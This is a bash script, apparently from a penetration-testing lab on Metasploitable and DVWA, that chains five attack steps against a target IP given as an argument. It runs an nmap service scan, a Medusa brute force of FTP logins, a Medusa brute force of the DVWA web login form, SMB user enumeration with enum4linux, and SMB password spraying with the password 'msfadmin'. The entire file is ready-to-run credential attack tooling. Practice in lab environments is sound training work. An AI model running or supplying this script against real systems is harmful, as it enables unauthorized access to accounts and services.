#!/usr/bin/env bash
set -euo pipefail

TARGET_IP="${1:-192.168.56.101}"
BASE_DIR="$(cd "$(dirname "${BASH_SOURCE[0]}")/.." && pwd)"
LOG_DIR="${BASE_DIR}/logs"
WL_DIR="${BASE_DIR}/wordlists"

echo "[1/5] Nmap"
nmap -n -sV -p 21,22,80,139,445 "${TARGET_IP}" | tee "${LOG_DIR}/01-nmap.txt"

echo "[2/5] Medusa FTP"
medusa -h "${TARGET_IP}" -U "${WL_DIR}/users.txt" -P "${WL_DIR}/pass.txt" -M ftp -t 4 | tee "${LOG_DIR}/02-medusa-ftp.txt"

echo "[3/5] Medusa DVWA"
medusa -h "${TARGET_IP}" -u admin -P "${WL_DIR}/pass.txt" -M web-form   -m FORM:"dvwa/login.php"   -m FORM-DATA:"post?username=^USER^&password=^PASS^&Login=Login"   -m DENY-SIGNAL:"Login failed" | tee "${LOG_DIR}/03-medusa-dvwa.txt"

echo "[4/5] Enumeracao SMB (enum4linux)"
enum4linux -U "${TARGET_IP}" | tee "${LOG_DIR}/04-enum-smb.txt"

echo "[5/5] Medusa SMB Password Spraying"
medusa -h "${TARGET_IP}" -U "${WL_DIR}/users.txt" -p msfadmin -M smbnt -t 4 | tee "${LOG_DIR}/05-medusa-smb.txt"
